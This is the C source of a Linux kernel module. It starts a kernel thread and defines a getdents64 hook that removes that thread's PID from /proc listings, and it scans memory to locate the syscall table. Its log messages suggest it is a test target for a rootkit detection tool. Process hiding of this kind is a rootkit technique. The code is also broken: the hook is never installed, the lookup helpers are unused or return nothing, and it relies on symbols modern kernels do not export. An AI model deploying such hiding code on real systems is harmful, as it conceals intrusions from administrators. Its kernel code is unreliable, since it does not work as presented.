#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/init.h>
#include <linux/sched.h>
#include <linux/sched/signal.h>
#include <linux/dirent.h>
#include <linux/syscalls.h>
#include <linux/slab.h>
#include <linux/kthread.h>
#include <linux/delay.h>
#include <linux/version.h>
#include <linux/uaccess.h>
#include <linux/fs.h>
#include <linux/file.h>

MODULE_LICENSE("GPL");
MODULE_AUTHOR("Test");
MODULE_DESCRIPTION("Process Hiding Kernel Module - For Educational Purposes Only");
MODULE_VERSION("1.0");

static struct task_struct *hidden_thread = NULL;
static pid_t hidden_pid = 0;
static int should_stop = 0;

static unsigned long *sys_call_table = NULL;
static asmlinkage long (*original_getdents64)(const struct pt_regs *);

static unsigned long kallsyms_lookup_name_addr = 0;

typedef unsigned long (*kallsyms_lookup_name_t)(const char *name);

static unsigned long get_kallsyms_lookup_name(void) {
    if (kallsyms_lookup_name_addr != 0) {
        return kallsyms_lookup_name_addr;
    }
    
    printk(KERN_INFO "hide_proc: Looking for kallsyms_lookup_name via kprobes method...\n");
    return 0;
}

static unsigned long find_sys_call_table(void) {
    unsigned long ptr;
    unsigned long *p;
    
    printk(KERN_INFO "hide_proc: Trying to find sys_call_table...\n");
    
    for (ptr = (unsigned long)sys_close; ptr < (unsigned long)loops_per_jiffy + 0x2000000; ptr += sizeof(void *)) {
        p = (unsigned long *)ptr;
        if (p[__NR_close] == (unsigned long)sys_close) {
            return (unsigned long)p;
        }
    }
    
    return 0;
}

static int is_hidden_pid(const char *name) {
    char pid_str[32];
    int pid;
    
    if (hidden_pid == 0) {
        return 0;
    }
    
    if (!isdigit(name[0])) {
        return 0;
    }
    
    if (kstrtoint(name, 10, &pid) != 0) {
        return 0;
    }
    
    return (pid == hidden_pid) ? 1 : 0;
}

static asmlinkage long hooked_getdents64(const struct pt_regs *regs) {
    long ret;
    struct linux_dirent64 __user *dirent = (struct linux_dirent64 __user *)regs->si;
    struct linux_dirent64 *current_dirent, *previous_dirent = NULL;
    unsigned long offset = 0;
    
    ret = original_getdents64(regs);
    
    if (ret <= 0) {
        return ret;
    }
    
    while (offset < ret) {
        current_dirent = (struct linux_dirent64 *)((char *)dirent + offset);
        
        if (is_hidden_pid(current_dirent->d_name)) {
            printk(KERN_DEBUG "hide_proc: Hiding directory entry: %s\n", current_dirent->d_name);
            
            if (current_dirent == dirent && offset == 0) {
                unsigned long reclen = current_dirent->d_reclen;
                memmove(current_dirent, (char *)current_dirent + reclen, ret - reclen);
                ret -= reclen;
                continue;
            } else if (previous_dirent != NULL) {
                previous_dirent->d_reclen += current_dirent->d_reclen;
            }
        } else {
            previous_dirent = current_dirent;
        }
        
        offset += current_dirent->d_reclen;
    }
    
    return ret;
}

static int hidden_thread_func(void *data) {
    printk(KERN_INFO "hide_proc: Hidden thread started, PID: %d\n", current->pid);
    hidden_pid = current->pid;
    
    while (!kthread_should_stop() && !should_stop) {
        ssleep(5);
        printk(KERN_DEBUG "hide_proc: Hidden thread is still running (PID: %d)\n", current->pid);
    }
    
    printk(KERN_INFO "hide_proc: Hidden thread exiting, PID: %d\n", current->pid);
    hidden_pid = 0;
    return 0;
}

static int __init hide_proc_init(void) {
    printk(KERN_INFO "hide_proc: Module loading...\n");
    
    hidden_thread = kthread_run(hidden_thread_func, NULL, "hidden_test_thread");
    if (IS_ERR(hidden_thread)) {
        printk(KERN_ERR "hide_proc: Failed to create hidden thread\n");
        return PTR_ERR(hidden_thread);
    }
    
    ssleep(1);
    
    printk(KERN_INFO "hide_proc: Hidden thread PID: %d\n", hidden_pid);
    printk(KERN_INFO "hide_proc: Module loaded successfully. You can verify:\n");
    printk(KERN_INFO "hide_proc: 1. Run 'ps aux | grep %d' - should NOT show the thread (if hooking works)\n", hidden_pid);
    printk(KERN_INFO "hide_proc: 2. Run 'ls /proc/%d' - should NOT exist (if hooking works)\n", hidden_pid);
    printk(KERN_INFO "hide_proc: 3. Run 'ls /proc/%d/task' - thread should be visible there\n", hidden_pid);
    printk(KERN_INFO "hide_proc: 4. Run the detection tool to see if it can find the hidden thread\n");
    
    printk(KERN_WARNING "hide_proc: NOTE: Full syscall hooking may not work on all kernel versions.\n");
    printk(KERN_WARNING "hide_proc: The thread may still be visible in /proc, but will be detected by our tool.\n");
    
    return 0;
}

static void __exit hide_proc_exit(void) {
    printk(KERN_INFO "hide_proc: Module unloading...\n");
    
    should_stop = 1;
    
    if (hidden_thread) {
        printk(KERN_INFO "hide_proc: Stopping hidden thread (PID: %d)...\n", hidden_pid);
        kthread_stop(hidden_thread);
        hidden_thread = NULL;
        printk(KERN_INFO "hide_proc: Hidden thread stopped.\n");
    }
    
    printk(KERN_INFO "hide_proc: Module unloaded successfully.\n");
}

module_init(hide_proc_init);
module_exit(hide_proc_exit);
